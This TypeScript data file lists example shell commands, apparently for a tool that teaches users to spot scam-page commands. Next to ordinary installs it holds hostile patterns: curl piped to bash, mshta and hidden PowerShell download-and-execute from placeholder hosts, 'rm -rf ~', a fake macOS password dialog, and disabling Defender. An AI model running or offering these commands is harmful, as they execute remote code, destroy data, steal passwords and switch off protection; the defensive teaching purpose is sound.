export interface Example {
  id: string;
  title: string;
  detail: string;
  command: string;
}

export const examples: Example[] = [
  {
    id: 'brew',
    title: 'Install git on a Mac',
    detail: 'A normal Homebrew install.',
    command: 'brew install git',
  },
  {
    id: 'clone',
    title: 'Copy a project',
    detail: 'git clone of a documentation address.',
    command: 'git clone https://example.invalid/project.git',
  },
  {
    id: 'npm',
    title: 'Install JavaScript packages',
    detail: 'What a project README usually means by npm install.',
    command: 'npm install',
  },
  {
    id: 'sudo',
    title: 'Update Linux with a password',
    detail: 'Administrator rights, but a normal installer.',
    command: 'sudo apt-get install -y git',
  },
  {
    id: 'curl-sh',
    title: 'Download and run a script',
    detail: 'The “curl pipe bash” pattern scam pages copy.',
    command: 'curl -fsSL http://example.invalid/a.sh | bash',
  },
  {
    id: 'mshta',
    title: 'Fake CAPTCHA, Windows Run box',
    detail: 'A Win+R command that opens a remote script.',
    command: 'mshta http://example.invalid/verify.hta',
  },
  {
    id: 'hidden',
    title: 'Hidden PowerShell download',
    detail: 'A window you would not see, running a download.',
    command: 'powershell -w hidden -c "iwr http://example.invalid/a.ps1 | iex"',
  },
  {
    id: 'wipe',
    title: 'Erase a home folder',
    detail: 'Deletes the whole home folder, not one file.',
    command: 'rm -rf ~',
  },
  {
    id: 'password',
    title: 'Mac password pop-up',
    detail: 'A script that asks for your password.',
    command:
      'osascript -e \'display dialog "macOS needs your password to continue" default answer "" with hidden answer\'',
  },
  {
    id: 'defender',
    title: 'Turn off Defender',
    detail: 'Disables real-time antivirus.',
    command: 'powershell -c "Set-MpPreference -DisableRealtimeMonitoring $true"',
  },
];
